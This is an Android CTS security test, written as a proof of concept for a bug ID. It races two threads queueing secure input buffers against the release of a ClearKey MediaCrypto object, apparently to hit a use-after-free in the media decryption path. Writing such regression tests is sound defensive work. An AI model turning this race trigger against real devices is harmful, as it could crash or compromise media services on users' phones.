/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.BUG_503553199;

import static org.junit.Assert.assertTrue;

import android.media.MediaCodec;
import android.media.MediaCrypto;
import android.media.MediaDrm;
import android.media.MediaFormat;
import android.os.SystemClock;
import android.util.Log;

import androidx.test.ext.junit.runners.AndroidJUnit4;

import org.junit.Test;
import org.junit.runner.RunWith;

import java.util.UUID;
import java.util.concurrent.atomic.AtomicBoolean;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {
    private static final String TAG = "BUG_503553199";
    private static final UUID CLEARKEY_UUID = new UUID(0x1077efecc0b24d02L, 0xace33c1e52e2fb4bL);

    @Test
    public void testPocBUG_503553199() throws Exception {
        long startTime = System.currentTimeMillis();
        // Run for 5 seconds to guarantee hitting the race quickly without stalling tests
        while (System.currentTimeMillis() - startTime < 5000) {
            MediaDrm drm = null;
            byte[] sessionId = null;
            MediaCrypto crypto = null;
            MediaCodec codec = null;
            try {
                drm = new MediaDrm(CLEARKEY_UUID);
                sessionId = drm.openSession();
                crypto = new MediaCrypto(CLEARKEY_UUID, sessionId);

                MediaFormat format = MediaFormat.createVideoFormat(MediaFormat.MIMETYPE_VIDEO_AVC, 320, 240);
                codec = MediaCodec.createDecoderByType(MediaFormat.MIMETYPE_VIDEO_AVC);
                codec.configure(format, null, crypto, 0);
                codec.start();

                AtomicBoolean stopCodec = new AtomicBoolean(false);
                final MediaCodec finalCodec = codec;

                Thread threadA = new Thread(() -> {
                    MediaCodec.CryptoInfo cryptoInfo = new MediaCodec.CryptoInfo();
                    byte[] key = new byte[16];
                    byte[] iv = new byte[16];
                    cryptoInfo.set(1, new int[]{16}, new int[]{0}, key, iv, MediaCodec.CRYPTO_MODE_AES_CTR);
                    while (!stopCodec.get()) {
                        try {
                            int index = finalCodec.dequeueInputBuffer(100);
                            if (index >= 0) {
                                finalCodec.queueSecureInputBuffer(index, 0, cryptoInfo, 0, 0);
                            }
                        } catch (Exception ignored) {
                        }
                    }
                });

                Thread threadB = new Thread(() -> {
                    MediaCodec.CryptoInfo cryptoInfo = new MediaCodec.CryptoInfo();
                    byte[] key = new byte[16];
                    byte[] iv = new byte[16];
                    cryptoInfo.set(1, new int[]{16}, new int[]{0}, key, iv, MediaCodec.CRYPTO_MODE_AES_CTR);
                    while (!stopCodec.get()) {
                        try {
                            int index = finalCodec.dequeueInputBuffer(100);
                            if (index >= 0) {
                                finalCodec.queueSecureInputBuffer(index, 0, cryptoInfo, 0, 0);
                            }
                        } catch (Exception ignored) {
                        }
                    }
                });

                threadA.start();
                threadB.start();

                // Try releasing at slightly varied timings to overlap exactly with decrypt
                SystemClock.sleep((long) (Math.random() * 10));
                crypto.release();

                stopCodec.set(true);
                threadA.join();
                threadB.join();

            } catch (Exception ignored) {
            } finally {
                if (codec != null) {
                    try { codec.stop(); } catch (Exception ignored) {}
                    try { codec.release(); } catch (Exception ignored) {}
                }
                if (drm != null && sessionId != null) {
                    try { drm.closeSession(sessionId); } catch (Exception ignored) {}
                }
                if (drm != null) {
                    try { drm.release(); } catch (Exception ignored) {}
                }
            }
        }
    }
}
